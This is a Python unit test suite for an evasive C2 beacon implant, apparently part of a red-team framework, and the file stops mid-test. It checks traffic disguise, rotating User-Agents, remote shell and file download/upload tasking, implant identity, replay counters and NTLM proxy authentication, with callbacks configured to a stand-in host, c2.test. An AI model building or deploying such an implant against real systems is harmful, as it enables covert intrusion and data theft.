#!/usr/bin/env python3
"""
Unit tests for the C2 beacon: encryption, evasion, command execution,
result reporting, and backoff logic.
"""

import base64
import inspect
import json
import os
import shutil
import socket
import struct
import sys
import tempfile
import threading
import time
import unittest
from pathlib import Path
from unittest.mock import MagicMock, patch

from software.tests import way_out_scratch
from tools.demo_env import key_b64, random_key

_KEY = random_key()


def _make_config(**overrides):
    cfg = {
        "c2": {
            "beacon_interval_seconds": 10,
            "jitter_percent": 20,
            "encryption_key": key_b64(_KEY),
            "proxy": {"mode": "none"},
            "https": {
                "enabled": True,
                "callback_url": "https://c2.test/api/v1/beacon",
                "verify_ssl": False,
            },
            "dns": {
                "enabled": True,
                "domain": "c2.test",
                "resolver": "8.8.8.8",
            },
        }
    }
    cfg["c2"].update(overrides)
    return cfg


class TestEncryption(unittest.TestCase):
    def test_encrypt_decrypt_roundtrip(self):
        from software.c2.beacon import Beacon
        config = _make_config()
        b = Beacon(config)

        data = {"cmd": "shell", "args": "whoami", "id": "task-1"}
        encrypted = b._encrypt(data)
        decrypted = b._decrypt(encrypted)

        self.assertEqual(decrypted, data)

    def test_explicit_key_used(self):
        from software.c2.beacon import Beacon

        key = os.urandom(32)
        key_b64 = base64.b64encode(key).decode()
        config = _make_config(encryption_key=key_b64)
        b = Beacon(config)

        self.assertEqual(b._key, key)

    def test_nonce_uniqueness(self):
        from software.c2.beacon import Beacon
        b = Beacon(_make_config())
        data = {"test": True}

        ct1 = b._encrypt(data)
        ct2 = b._encrypt(data)

        self.assertNotEqual(ct1, ct2)


class TestEvasion(unittest.TestCase):
    def test_evasive_url_randomized(self):
        from software.c2.beacon import Beacon
        b = Beacon(_make_config())

        urls = {b._evasive_url("beacon") for _ in range(20)}
        self.assertGreater(len(urls), 5)

    def test_evasive_url_contains_endpoint(self):
        from software.c2.beacon import Beacon
        b = Beacon(_make_config())
        url = b._evasive_url("register")
        self.assertIn("register", url)

    def test_evasive_headers_have_required_fields(self):
        from software.c2.beacon import Beacon
        b = Beacon(_make_config())
        headers = b._evasive_headers()

        self.assertIn("User-Agent", headers)
        self.assertIn("Accept", headers)
        self.assertIn("Content-Type", headers)
        self.assertNotEqual(headers["User-Agent"], "CiscoIPPhone/1.0")

    def test_user_agent_rotates(self):
        from software.c2.beacon import Beacon
        b = Beacon(_make_config())

        uas = {b._evasive_headers()["User-Agent"] for _ in range(50)}
        self.assertGreater(len(uas), 3)

    def test_wrap_payload_has_decoys(self):
        from software.c2.beacon import Beacon
        b = Beacon(_make_config())

        wrapped = b._wrap_payload({"test": "data"})
        self.assertGreater(len(wrapped), 3)

    def test_wrap_unwrap_roundtrip(self):
        from software.c2.beacon import Beacon
        b = Beacon(_make_config())

        original = {"cmd": "shell", "args": "id"}
        wrapped = b._wrap_payload(original)
        unwrapped = b._unwrap_response(wrapped)

        self.assertEqual(unwrapped, original)

    def test_payload_field_name_varies(self):
        from software.c2.beacon import Beacon
        b = Beacon(_make_config())

        from software.c2.beacon import _PAYLOAD_FIELDS
        data = {"test": True}

        fields_used = set()
        for _ in range(50):
            wrapped = b._wrap_payload(data)
            for k in wrapped:
                if k in _PAYLOAD_FIELDS:
                    fields_used.add(k)
        self.assertGreater(len(fields_used), 3)


class TestTheUptimeTheBeaconReports(unittest.TestCase):
    """`uptime` is this beacon's own age, which is what the panel labels.

    It used to read `/proc/uptime`. Two things were wrong with that, and
    the operator interface showed both:

    * **On any host without procfs it is zero, for ever.** macOS and the
      BSDs have no `/proc/uptime`, so the agent header read `up 0s` from
      the moment a beacon checked in until it died -- measured against a
      live beacon on 2026-12-04, which is how this was found.
    * **Where procfs does exist it is the host's uptime**, not this
      process's. The header prints it beside the PID, where `up 3d 4h`
      reads as "this beacon has run three days" and meant "this machine
      was booted three days ago". A beacon started a minute ago on a
      long-lived server claimed the server's age as its own.

    `time.monotonic` and not the wall clock: a beacon outlives an NTP
    step or a manual clock change, and an uptime that jumps backwards is
    worse than one that is merely wrong.
    """

    def _beacon(self):
        from software.c2.beacon import Beacon

        return Beacon(_make_config())

    def test_a_fresh_beacon_reports_about_no_uptime(self):
        self.assertLess(self._beacon()._get_uptime(), 2)

    def test_the_uptime_is_this_process_and_not_the_host(self):
        beacon = self._beacon()
        # A host that has been up for a week does not lend its age to a
        # beacon started a moment ago.
        self.assertLess(beacon._get_uptime(), 2,
                        "the beacon reports an age it did not earn; this "
                        "is the /proc/uptime reading the header printed "
                        "beside the PID")

    def test_the_uptime_advances(self):
        beacon = self._beacon()
        before = beacon._get_uptime()
        beacon._started -= 5.0
        self.assertEqual(beacon._get_uptime(), before + 5,
                         "the reported uptime does not move, so the "
                         "header's counter has nothing to count")

    def test_it_is_monotonic_and_not_the_wall_clock(self):
        from software.c2.beacon import Beacon

        # The docstring stripped first. Its whole job is to name the two
        # readings this forbids, so a scan over the raw source fires on
        # the prose explaining the rule -- which is the fourth time that
        # has happened in this repository.
        source = inspect.getsource(Beacon._get_uptime)
        body = source.split('"""')[-1]

        self.assertIn("monotonic", body)
        self.assertNotIn("/proc/uptime", body,
                         "the host's uptime is back")
        self.assertNotIn("time.time()", body,
                         "an NTP step would move this beacon's uptime")


class TestShellExecution(unittest.TestCase):
    def test_shell_captures_stdout(self):
        from software.c2.beacon import Beacon
        b = Beacon(_make_config())

        if os.name == "nt":
            output = b._exec_shell("echo hello_world")
        else:
            output = b._exec_shell("echo hello_world")
        self.assertIn("hello_world", output)

    def test_shell_captures_stderr(self):
        from software.c2.beacon import Beacon
        b = Beacon(_make_config())

        if os.name == "nt":
            output = b._exec_shell("echo error_msg 1>&2")
        else:
            output = b._exec_shell("echo error_msg >&2")
        self.assertIn("error_msg", output)

    def test_shell_timeout(self):
        from software.c2.beacon import Beacon
        b = Beacon(_make_config())

        if os.name == "nt":
            output = b._exec_shell("ping -n 10 127.0.0.1", timeout=1)
        else:
            output = b._exec_shell("sleep 10", timeout=1)
        self.assertIn("timeout", output.lower())

    def test_shell_nonzero_exit(self):
        from software.c2.beacon import Beacon
        b = Beacon(_make_config())

        if os.name == "nt":
            output = b._exec_shell("cmd /c exit 42")
        else:
            output = b._exec_shell("exit 42")
        self.assertIn("exit", output.lower())

    def test_output_truncated(self):
        from software.c2.beacon import Beacon
        b = Beacon(_make_config())

        if os.name == "nt":
            cmd = 'python -c "print(\'A\' * 100000)"'
        else:
            cmd = "python3 -c \"print('A' * 100000)\""
        output = b._exec_shell(cmd)
        self.assertLessEqual(len(output), 65536)


class TestFileOps(unittest.TestCase):
    def test_ls(self):
        from software.c2.beacon import Beacon
        b = Beacon(_make_config())

        with tempfile.TemporaryDirectory() as tmpdir:
            (Path(tmpdir) / "file1.txt").write_text("hello")
            (Path(tmpdir) / "file2.txt").write_text("world")

            output = b._exec_ls(tmpdir)
            self.assertIn("file1.txt", output)
            self.assertIn("file2.txt", output)

    def test_ls_nonexistent(self):
        from software.c2.beacon import Beacon
        b = Beacon(_make_config())
        output = b._exec_ls("/nonexistent/path/xyz")
        self.assertIn("No such file", output)

    def test_cat(self):
        from software.c2.beacon import Beacon
        b = Beacon(_make_config())

        with tempfile.TemporaryDirectory() as tmpdir:
            target = Path(tmpdir) / "test.txt"
            target.write_text("test content 12345")
            output = b._exec_cat(str(target))
            self.assertIn("test content 12345", output)

    def test_pwd_and_cd(self):
        from software.c2.beacon import Beacon
        b = Beacon(_make_config())

        original = os.getcwd()
        tmpdir = tempfile.mkdtemp()
        try:
            pwd = b._exec_pwd()
            self.assertEqual(pwd, original)

            result = b._exec_cd(tmpdir)
            self.assertEqual(os.path.realpath(os.getcwd()), os.path.realpath(result))
        finally:
            os.chdir(original)
            shutil.rmtree(tmpdir, ignore_errors=True)

    def test_mkdir_and_rm(self):
        from software.c2.beacon import Beacon
        b = Beacon(_make_config())

        with tempfile.TemporaryDirectory() as tmpdir:
            target = os.path.join(tmpdir, "sub", "dir")
            output = b._exec_mkdir(target)
            self.assertIn("Created", output)
            self.assertTrue(Path(target).is_dir())

            output = b._exec_rm(target)
            self.assertIn("Removed", output)
            self.assertFalse(Path(target).exists())

    def test_write_and_cat(self):
        from software.c2.beacon import Beacon
        b = Beacon(_make_config())

        with tempfile.TemporaryDirectory() as tmpdir:
            target = os.path.join(tmpdir, "test.txt")
            b._exec_write(target, "written content")
            output = b._exec_cat(target)
            self.assertEqual(output, "written content")

    def test_cp(self):
        from software.c2.beacon import Beacon
        b = Beacon(_make_config())

        with tempfile.TemporaryDirectory() as tmpdir:
            src = Path(tmpdir) / "src.txt"
            dst = Path(tmpdir) / "dst.txt"
            src.write_text("copy me")

            output = b._exec_cp(str(src), str(dst))
            self.assertIn("Copied", output)
            self.assertEqual(dst.read_text(), "copy me")

    def test_mv(self):
        from software.c2.beacon import Beacon
        b = Beacon(_make_config())

        with tempfile.TemporaryDirectory() as tmpdir:
            src = Path(tmpdir) / "src.txt"
            dst = Path(tmpdir) / "dst.txt"
            src.write_text("move me")

            output = b._exec_mv(str(src), str(dst))
            self.assertIn("Moved", output)
            self.assertFalse(src.exists())
            self.assertEqual(dst.read_text(), "move me")

    def test_download(self):
        from software.c2.beacon import Beacon
        b = Beacon(_make_config())

        with tempfile.TemporaryDirectory() as tmpdir:
            target = Path(tmpdir) / "test.bin"
            target.write_bytes(b"\x00\x01\x02\x03")
            result = b._exec_download(str(target))
            self.assertEqual(result["size"], 4)
            self.assertEqual(
                base64.b64decode(result["data"]),
                b"\x00\x01\x02\x03",
            )

    def test_upload(self):
        from software.c2.beacon import Beacon
        b = Beacon(_make_config())

        with tempfile.TemporaryDirectory() as tmpdir:
            target = os.path.join(tmpdir, "uploaded.bin")
            data = base64.b64encode(b"uploaded content").decode()

            output = b._exec_upload(target, data)
            self.assertIn("Uploaded", output)
            self.assertEqual(Path(target).read_bytes(), b"uploaded content")


class TestTaskDispatcher(unittest.TestCase):
    def test_sleep_updates_interval(self):
        from software.c2.beacon import Beacon
        b = Beacon(_make_config())
        b.https_enabled = False

        b._process_tasking({"cmd": "sleep", "args": "60 30"})
        self.assertEqual(b.interval, 60)
        self.assertAlmostEqual(b.jitter, 0.3, places=2)

    def test_kill_stops_beacon(self):
        from software.c2.beacon import Beacon
        b = Beacon(_make_config())
        b._running = True
        b.https_enabled = False

        b._process_tasking({"cmd": "kill"})
        self.assertFalse(b._running)

    def test_shell_executes_command(self):
        from software.c2.beacon import Beacon
        b = Beacon(_make_config())
        b.https_enabled = False

        if os.name == "nt":
            b._process_tasking({"cmd": "shell", "args": "echo dispatcher_test"})
        else:
            b._process_tasking({"cmd": "shell", "args": "echo dispatcher_test"})

    @patch("software.c2.beacon.Beacon._https_post")
    def test_result_sent_back(self, mock_post):
        from software.c2.beacon import Beacon
        b = Beacon(_make_config())
        b._agent_id = "test-agent"

        b._process_tasking({
            "id": "task-42",
            "cmd": "pwd",
        })

        mock_post.assert_called()
        call_args = mock_post.call_args
        self.assertEqual(call_args[0][0], "result")
        result_data = call_args[0][1]
        self.assertEqual(result_data["task_id"], "task-42")
        self.assertEqual(result_data["status"], "ok")

    def test_unknown_command_returns_error(self):
        from software.c2.beacon import Beacon
        b = Beacon(_make_config())
        b.https_enabled = False

        b._process_tasking({"cmd": "nonexistent_cmd"})


class TestBackoff(unittest.TestCase):
    @patch("time.sleep")
    def test_backoff_increases_with_failures(self, mock_sleep):
        from software.c2.beacon import Beacon
        b = Beacon(_make_config())

        b._consecutive_failures = 1
        b._backoff_sleep()
        delay_1 = mock_sleep.call_args[0][0]

        mock_sleep.reset_mock()

        b._consecutive_failures = 5
        b._backoff_sleep()
        delay_5 = mock_sleep.call_args[0][0]

        self.assertGreater(delay_5, delay_1)

    @patch("time.sleep")
    def test_backoff_capped_at_300s(self, mock_sleep):
        from software.c2.beacon import Beacon
        b = Beacon(_make_config())

        b._consecutive_failures = 100
        b._backoff_sleep()
        delay = mock_sleep.call_args[0][0]

        self.assertLessEqual(delay, 360)  # 300 + 20% jitter max


class TestRegistration(unittest.TestCase):
    @patch("software.c2.beacon.Beacon._https_post")
    def test_successful_registration(self, mock_post):
        from software.c2.beacon import Beacon

        mock_post.return_value = {"success": True, "agent_id": "raccoon-7"}
        b = Beacon(_make_config())

        result = b._register_https()
        self.assertTrue(result)
        self.assertEqual(b._agent_id, "raccoon-7")
        self.assertTrue(b._registered)

    @patch("software.c2.beacon.Beacon._https_post")
    def test_failed_registration(self, mock_post):
        from software.c2.beacon import Beacon

        mock_post.return_value = None
        b = Beacon(_make_config())

        result = b._register_https()
        self.assertFalse(result)
        self.assertFalse(b._registered)


class TestImplantId(unittest.TestCase):
    """What the id has to be, and what it may not be.

    The finding in *Known limits* names two things: two implants on one
    host are one agent, and **the id is computable by anyone who knows the
    hostname** on a host with no `/sys/class/net/eth0/address`. The second
    half needs no new state to fix -- the beacon already holds exactly one
    secret, its AES key -- so it is fixed here and the first half, which
    needs a persistent per-implant artifact on a target's disk, is not.
    """

    @staticmethod
    def _public_facts():
        """The string the old derivation hashed, rebuilt from public facts.

        Deliberately a copy of the code's own `raw`: this test's whole
        point is that an outsider can assemble this much, so it assembles
        it the way an outsider would.
        """
        import platform

        raw = "%s:%s" % (platform.node(), platform.machine())
        try:
            with open("/sys/class/net/eth0/address") as handle:
                raw += ":%s" % handle.read().strip()
        except (FileNotFoundError, PermissionError):
            pass
        return raw

    def test_id_is_deterministic(self):
        from software.c2.beacon import Beacon
        b1 = Beacon(_make_config())
        b2 = Beacon(_make_config())
        self.assertEqual(b1._implant_id, b2._implant_id)

    def test_id_is_16_hex_chars(self):
        from software.c2.beacon import Beacon
        b = Beacon(_make_config())
        self.assertEqual(len(b._implant_id), 16)
        int(b._implant_id, 16)

    def test_the_id_is_not_the_bare_hash_of_public_facts(self):
        # The regression this names: going back to
        # `sha256(hostname:machine[:mac])` makes the id computable by
        # anybody who knows the hostname, which is the half of the finding
        # this closes.
        import hashlib

        from software.c2.beacon import Beacon

        guess = hashlib.sha256(
            self._public_facts().encode()).hexdigest()[:16]
        self.assertNotEqual(
            Beacon(_make_config())._implant_id, guess,
            "the implant id is a plain hash of public facts, so anyone who "
            "knows the hostname can compute it")

    def test_the_id_is_the_hmac_of_those_facts_under_the_beacons_key(self):
        # Said positively as well as negatively, so the test states what
        # the id *is* and a reader does not have to infer it.
        import hashlib
        import hmac

        from software.c2.beacon import Beacon

        expected = hmac.new(_KEY, self._public_facts().encode(),
                            hashlib.sha256).hexdigest()[:16]
        self.assertEqual(Beacon(_make_config())._implant_id, expected)

    def test_two_builds_on_one_host_with_different_keys_differ(self):
        # One host, two builds, two keys -- which is what an operator who
        # generates a second build gets. Before this they were one agent
        # sharing one task queue, and tasking is dequeued, so whichever
        # polled first took the task.
        from software.c2.beacon import Beacon

        other = random_key()
        self.assertNotEqual(other, _KEY)
        first = Beacon(_make_config())._implant_id
        second = Beacon(_make_config(
            encryption_key=key_b64(other)))._implant_id
        self.assertNotEqual(first, second)

    def test_the_id_carries_no_part_of_the_key(self):
        # It is sent to the server and, on the DNS leg, appears in a query.
        # Sixty-four bits of HMAC output over known input is safe; a slice
        # of the key would not be.
        import base64

        from software.c2.beacon import Beacon

        ident = Beacon(_make_config())._implant_id
        for rendering in (_KEY.hex(), base64.b64encode(_KEY).decode(),
                          _KEY.hex().upper()):
            self.assertNotIn(ident.lower(), rendering.lower())
            for start in range(0, max(1, len(rendering) - 8)):
                self.assertNotEqual(ident.lower(),
                                    rendering[start:start + 16].lower())


class TestAPersistedImplantIdentity(unittest.TestCase):
    """`c2.implant_identity_file`, which is the operator's half of the id.

    `TestImplantId` above closed the half that needed no decision: the id
    is an HMAC under the build's key, so a hostname no longer computes it.
    The half that was left -- two copies of **one** build on one host
    deriving the same id -- cannot be closed by anything either copy can
    compute. It needs something that differs between them and survives a
    restart, and the only place to keep that is a file on the host, which
    is a forensic artifact and therefore the operator's call.

    So it is a decision the operator writes down, and what they write is
    *where*: empty means today's derived id and nothing on disk, a path
    means "keep an identity there". Naming the place is naming the cost.
    """

    def setUp(self):
        # `way_out_scratch.scratch`, not `tempfile.mkdtemp()`, and the
        # reason is this module's own validator: `tempfile.gettempdir()`
        # **is** `/tmp` on Linux, and `_implant_identity_path` refuses
        # `/tmp` by name. Written with `mkdtemp` first, these ten tests
        # passed on macOS -- where the default is `/var/folders/...` --
        # and raised that refusal on every Linux runner. That is the third
        # time this rule has caught a harness in this repository, and
        # `way_out_scratch` is the module the first two left behind.
        self.dir = Path(way_out_scratch.scratch(self, "raccoon-identity-"))

    def beacon(self, path=None, **extra):
        from software.c2.beacon import Beacon

        c2 = dict(extra)
        if path is not None:
            c2["implant_identity_file"] = str(path)
        return Beacon(_make_config(**c2))

    # ── the default, which must not change ──

    def test_without_the_key_nothing_is_written_and_the_id_is_derived(self):
        import hashlib
        import hmac
        import platform

        raw = "%s:%s" % (platform.node(), platform.machine())
        try:
            with open("/sys/class/net/eth0/address") as handle:
                raw += ":%s" % handle.read().strip()
        except (FileNotFoundError, PermissionError):
            pass
        expected = hmac.new(_KEY, raw.encode(), hashlib.sha256).hexdigest()[:16]
        self.assertEqual(self.beacon()._implant_id, expected)
        self.assertEqual(list(self.dir.iterdir()), [],
                         "a build with no identity file configured wrote one")

    # ── what the key buys ──

    def test_the_first_run_mints_an_identity_and_keeps_it_0600(self):
        path = self.dir / "identity"
        ident = self.beacon(path)._implant_id
        self.assertTrue(path.exists(), "no identity file was written")
        self.assertEqual(os.stat(path).st_mode & 0o777, 0o600)
        self.assertEqual(len(ident), 16)
        int(ident, 16)
        self.assertIn(ident, path.read_text())

    def test_a_second_run_reads_the_same_identity(self):
        path = self.dir / "identity"
        first = self.beacon(path)._implant_id
        second = self.beacon(path)._implant_id
        self.assertEqual(first, second,
                         "the identity did not survive a restart, so every "
                         "boot would register a new agent")

    def test_two_copies_of_one_build_on_one_host_now_differ(self):
        # The finding, as behaviour. Same config, same key, same host --
        # two places to keep an identity.
        first = self.beacon(self.dir / "one")._implant_id
        second = self.beacon(self.dir / "two")._implant_id
        self.assertNotEqual(first, second)

    def test_the_identity_is_not_the_derived_id(self):
        # Minted rather than seeded from the host facts: an identity that
        # is a copy of the derived id buys nothing.
        path = self.dir / "identity"
        self.assertNotEqual(self.beacon(path)._implant_id,
                            self.beacon()._implant_id)

    # ── refusals, which are refusals and not defaults ──

    def test_a_path_under_tmp_is_refused_with_the_privatetmp_reason(self):
        from software.c2.beacon import Beacon

        for raw in ("/tmp", "/tmp/identity"):
            with self.subTest(raw=raw):
                with self.assertRaises(ValueError) as ctx:
                    Beacon(_make_config(implant_identity_file=raw))
                said = str(ctx.exception)
                self.assertIn("implant_identity_file", said)
                self.assertIn("PrivateTmp", said)

    def test_a_relative_path_is_refused(self):
        from software.c2.beacon import Beacon

        with self.assertRaises(ValueError) as ctx:
            Beacon(_make_config(implant_identity_file="identity"))
        self.assertIn("absolute", str(ctx.exception))

    def test_a_non_string_is_refused_rather_than_coerced(self):
        from software.c2.beacon import Beacon

        for raw in (5, True, ["/opt/x"], {"path": "/opt/x"}):
            with self.subTest(raw=raw):
                with self.assertRaises(ValueError):
                    Beacon(_make_config(implant_identity_file=raw))

    # ── and what happens when the disk will not play ──

    def test_an_unwritable_place_falls_back_rather_than_crashing(self):
        # An implant that cannot write its identity must still check in.
        # Logged, because a silent fallback is a silent re-registration.
        path = self.dir / "nowhere" / "deeper" / "identity"
        with patch("builtins.open", side_effect=PermissionError("no")):
            with self.assertLogs("raccoon.c2", "WARNING") as logs:
                ident = self.beacon(path)._implant_id
        self.assertEqual(len(ident), 16)
        self.assertTrue(any("identity" in line.lower() for line in logs.output),
                        logs.output)

    def test_a_write_that_fails_is_said_so_and_not_swallowed(self):
        # The read failing and the write failing are two paths and two
        # messages. A mutation found that only the first was tested: the
        # write's `except OSError` could lose its `logger.warning` and
        # nothing noticed, which is the silent re-registration this is
        # supposed to make loud.
        path = self.dir / "identity"
        with patch("software.c2.beacon.os.open",
                   side_effect=OSError("read-only file system")):
            with self.assertLogs("raccoon.c2", "WARNING") as logs:
                ident = self.beacon(path)._implant_id
        self.assertEqual(len(ident), 16, "it did not fall back to a usable id")
        said = " ".join(logs.output).lower()
        self.assertIn("identity", said)
        self.assertIn("could not be written", said)

    def test_a_corrupted_file_is_replaced_and_said_so(self):
        path = self.dir / "identity"
        path.write_text("not hex at all\n")
        with self.assertLogs("raccoon.c2", "WARNING") as logs:
            ident = self.beacon(path)._implant_id
        self.assertEqual(len(ident), 16)
        int(ident, 16)
        self.assertIn(ident, path.read_text(),
                      "the corrupted file was not replaced")
        self.assertTrue(any("identity" in line.lower() for line in logs.output),
                        logs.output)


class TestTheEnvelopeCarriesAMonotonicSequence(unittest.TestCase):
    """The counter the replay entry was missing a place for.

    `c2.implant_identity_file` named the place; this is what goes in it.
    Every envelope the beacon encrypts carries `seq`, one higher than the
    last, and the server refuses a payload whose `seq` it has already
    seen -- which is the thing the nonce cache cannot be, since a key
    holder can re-encrypt the same payload and the cache only sees bytes.

    **On the same key, and off without it.** No identity file means no
    counter and no `seq`, which is why this could be added without
    touching one existing assertion about what an envelope contains.
    """

    def setUp(self):
        # Off `/tmp`, for the reason `_implant_identity_path` refuses it
        # and `way_out_scratch` exists.
        self.dir = Path(way_out_scratch.scratch(self, "raccoon-seq-"))

    def beacon(self, with_identity=True):
        from software.c2.beacon import Beacon

        c2 = {}
        if with_identity:
            c2["implant_identity_file"] = str(self.dir / "identity")
        return Beacon(_make_config(**c2))

    def payload_of(self, beacon, data=None):
        import base64 as b64
        import json as js

        raw = b64.b64decode(beacon._encrypt(data or {"action": "beacon"}))
        from software.c2.beacon import _aes_gcm_decrypt

        return js.loads(_aes_gcm_decrypt(beacon._key, raw[:12], raw[12:]))

    def test_without_an_identity_file_no_sequence_is_sent(self):
        # The default, and the whole reason this is additive.
        self.assertNotIn("seq", self.payload_of(self.beacon(False)))

    def test_each_envelope_carries_the_next_number(self):
        beacon = self.beacon()
        self.assertEqual([self.payload_of(beacon)["seq"] for _ in range(4)],
                         [1, 2, 3, 4])

    def test_the_counter_survives_a_restart(self):
        first = self.beacon()
        self.payload_of(first)
        self.payload_of(first)
        # A second process, the same file: the next number must not be
        # one, or a restart would hand the server numbers it has already
        # refused and the implant would go silent.
        self.assertEqual(self.payload_of(self.beacon())["seq"], 3)

    def test_the_counter_file_is_0600(self):
        beacon = self.beacon()
        self.payload_of(beacon)
        path = Path(str(self.dir / "identity") + ".seq")
        self.assertTrue(path.exists(), "no counter file was written")
        self.assertEqual(os.stat(path).st_mode & 0o777, 0o600)

    def test_a_counter_that_cannot_be_written_says_so_and_sends_none(self):
        # An implant that cannot persist a counter must still check in --
        # and must not send a number it cannot promise to increase, which
        # would make the server refuse everything after a restart.
        beacon = self.beacon()
        with patch("software.c2.beacon.os.replace",
                   side_effect=OSError("read-only file system")):
            with self.assertLogs("raccoon.c2", "WARNING") as logs:
                payload = self.payload_of(beacon)
        self.assertNotIn("seq", payload)
        self.assertTrue(any("sequence" in line.lower() for line in logs.output),
                        logs.output)

    def test_a_corrupted_counter_is_refused_rather_than_restarted_at_one(self):
        # Starting again at one would be the worst answer: the server has
        # seen higher numbers and would refuse every check-in from here.
        # No number at all leaves the nonce cache standing.
        beacon = self.beacon()
        self.payload_of(beacon)
        path = Path(str(self.dir / "identity") + ".seq")
        path.write_text("not a number\n")
        with self.assertLogs("raccoon.c2", "WARNING") as logs:
            payload = self.payload_of(self.beacon())
        self.assertNotIn("seq", payload)
        self.assertTrue(any("sequence" in line.lower() for line in logs.output),
                        logs.output)

    def test_the_number_is_written_before_it_is_sent(self):
        # Read back off disk rather than off the object: a counter that
        # is sent before it is persisted hands out a number a crash would
        # let it hand out again.
        beacon = self.beacon()
        sent = self.payload_of(beacon)["seq"]
        path = Path(str(self.dir / "identity") + ".seq")
        self.assertEqual(int(path.read_text().strip()), sent)


# ── NTLM proxy relay ──


class _FakeNtlmProxy:
    """Minimal upstream proxy that demands NTLM for CONNECT, then echoes bytes.

    Records the Type 1 and Type 3 messages it receives so tests can inspect the
    credentials the relay actually put on the wire.
    """

    def __init__(self, require_auth=True, close_after_407=False):
        self.require_auth = require_auth
        self.close_after_407 = close_after_407
        self.challenge = b"\x01\x02\x03\x04\x05\x06\x07\x08"
        self.type1 = None
        self.type3 = None
        self.connections = 0
        self._sock = None
        self._port = 0
        self._running = False

    @property
    def port(self):
        return self._port

    def start(self):
        self._sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self._sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self._sock.bind(("127.0.0.1", 0))
        self._port = self._sock.getsockname()[1]
        self._sock.listen(10)
        self._running = True
        threading.Thread(target=self._accept, daemon=True).start()
        return self._port

    def stop(self):
        self._running = False
        if self._sock:
            self._sock.close()
            self._sock = None

    def _accept(self):
        while self._running:
            try:
                conn, _ = self._sock.accept()
            except OSError:
                break
            self.connections += 1
            threading.Thread(target=self._handle, args=(conn,), daemon=True).start()

    def _make_type2(self):
        target_info = b"\x02\x00\x08\x00T\x00E\x00S\x00T\x00\x00\x00\x00\x00"
        msg = bytearray(56)
        msg[0:8] = b"NTLMSSP\x00"
        struct.pack_into("<I", msg, 8, 2)
        struct.pack_into("<HHI", msg, 12, 0, 0, 56)
        struct.pack_into("<I", msg, 20, 0x00088205)
        msg[24:32] = self.challenge
        struct.pack_into("<HHI", msg, 40, len(target_info), len(target_info), 56)
        return bytes(msg) + target_info

    def _handle(self, conn):
        try:
            conn.settimeout(10)
            while True:
                request_line = _read_line(conn)
                if not request_line:
                    return
                headers = {}
                while True:
                    line = _read_line(conn)
                    if not line:
                        break
                    name, _, value = line.partition(":")
                    headers[name.strip().lower()] = value.strip()

                if not self.require_auth:
                    conn.sendall(b"HTTP/1.1 200 Connection Established\r\n\r\n")
                    self._echo(conn)
                    return

                auth = headers.get("proxy-authorization", "")
                if not auth:
                    extra = "Connection: close\r\n" if self.close_after_407 else ""
                    conn.sendall(
                        f"HTTP/1.1 407 Proxy Authentication Required\r\n"
                        f"Proxy-Authenticate: NTLM\r\nContent-Length: 0\r\n"
                        f"{extra}\r\n".encode())
                    if self.close_after_407:
                        return
                    continue

                token = base64.b64decode(auth.split(" ", 1)[1])
                msg_type = struct.unpack_from("<I", token, 8)[0]

                if msg_type == 1:
                    self.type1 = token
                    challenge_b64 = base64.b64encode(self._make_type2()).decode()
                    conn.sendall(
                        f"HTTP/1.1 407 Proxy Authentication Required\r\n"
                        f"Proxy-Authenticate: NTLM {challenge_b64}\r\n"
                        f"Content-Length: 0\r\n\r\n".encode())
                    continue

                if msg_type == 3:
                    self.type3 = token
                    conn.sendall(b"HTTP/1.1 200 Connection Established\r\n\r\n")
                    self._echo(conn)
                    return

                conn.sendall(b"HTTP/1.1 400 Bad Request\r\n\r\n")
                return
        except Exception:
            pass
        finally:
            try:
                conn.close()
            except Exception:
                pass

    @staticmethod
    def _echo(conn):
        try:
            while True:
                data = conn.recv(4096)
                if not data:
                    break
                conn.sendall(data)
        except Exception:
            pass


def _read_line(sock):
    """Read one CRLF-terminated line, returning '' on blank line or EOF."""
    buf = []
    while True:
        b = sock.recv(1)
        if not b:
            return "".join(buf)
        if b == b"\n":
            break
        if b != b"\r":
            buf.append(b.decode("latin-1"))
    return "".join(buf)


def _parse_type3(msg):
    """Unpack a Type 3 message into its fields for assertions."""
    def field(offset):
        length, _, off = struct.unpack_from("<HHI", msg, offset)
        return msg[off:off + length]

    return {
        "signature": msg[0:8],
        "type": struct.unpack_from("<I", msg, 8)[0],
        "flags": struct.unpack_from("<I", msg, 60)[0],
        "lm": field(12),
        "nt": field(20),
        "domain": field(28).decode("utf-16-le"),
        "user": field(36).decode("utf-16-le"),
        "workstation": field(44).decode("utf-16-le"),
        "session_key": field(52),
    }


class TestNtlmPrimitives(unittest.TestCase):
    """MD4 and NTLMv2 key derivation against published reference vectors."""

    def test_md4_rfc1320_vectors(self):
        from software.c2.beacon import _NtlmProxyRelay

        vectors = {
            b"": "31d6cfe0d16ae931b73c59d7e0c089c0",
            b"a": "bde52cb31de33e46245e05fbdbd6fb24",
            b"abc": "a448017aaf21d8525fc10ae87aa6729d",
            b"message digest": "d9130a8164549fe818874806e1c7014b",
            b"abcdefghijklmnopqrstuvwxyz": "d79e1c308aa5bbcdeea8ed63df412da9",
            b"1234567890" * 8: "e33b4ddc9c38f2199c3e7b164fcc0536",
        }
        for data, expected in vectors.items():
            self.assertEqual(_NtlmProxyRelay._md4(data).hex(), expected,
                             f"MD4 mismatch for {data!r}")

    def test_ntowfv1_ms_nlmp_vector(self):
        """MS-NLMP 4.2.4.1.1: NTOWFv1 of password 'Password'."""
        from software.c2.beacon import _NtlmProxyRelay

        nt_hash = _NtlmProxyRelay._md4("Password".encode("utf-16-le"))
        self.assertEqual(nt_hash.hex(), "a4f49c406510bdcab6824ee7c30fd852")

    def test_ntowfv2_ms_nlmp_vector(self):
        """MS-NLMP 4.2.4.1.1: NTOWFv2 for User/Domain/Password."""
        from software.c2.beacon import _NtlmProxyRelay

        nt_hash = _NtlmProxyRelay._md4("Password".encode("utf-16-le"))
        identity = ("USER" + "Domain").encode("utf-16-le")
        self.assertEqual(_NtlmProxyRelay._hmac_md5(nt_hash, identity).hex(),
                         "0c868a403bfd7a93a3001ef22ef02e3f")


class TestNtlmIdentity(unittest.TestCase):
    def test_backslash_form(self):
        from software.c2.beacon import _NtlmProxyRelay
        self.assertEqual(_NtlmProxyRelay._split_identity("CORP\\alice", ""),
                         ("alice", "CORP"))

    def test_forward_slash_form(self):
        from software.c2.beacon import _NtlmProxyRelay
        self.assertEqual(_NtlmProxyRelay._split_identity("CORP/alice", ""),
                         ("alice", "CORP"))

    def test_upn_form(self):
        from software.c2.beacon import _NtlmProxyRelay
